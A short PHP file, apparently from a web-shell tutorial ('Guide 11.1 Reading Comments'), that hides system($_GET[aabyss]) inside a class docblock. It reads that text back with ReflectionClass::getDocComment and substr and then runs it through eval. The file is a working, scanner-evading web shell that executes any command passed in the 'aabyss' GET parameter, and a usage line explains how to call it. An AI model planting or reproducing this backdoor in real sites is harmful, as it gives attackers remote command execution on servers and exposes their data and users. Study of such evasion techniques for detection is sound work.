<?php
// Demo for Guide 11.1 Reading Comments | 手册 11.1 读取注释
// 通过 ReflectionClass::getDocComment 读取注释中的恶意代码并 eval 执行
// 用法 Usage: GET aabyss=<command>
    /**   
    * system($_GET[aabyss]);
    */  
class User { }  
$user = new ReflectionClass('User');
$comment = $user->getDocComment();
$f = substr($comment , 14 , 22);
eval($f);
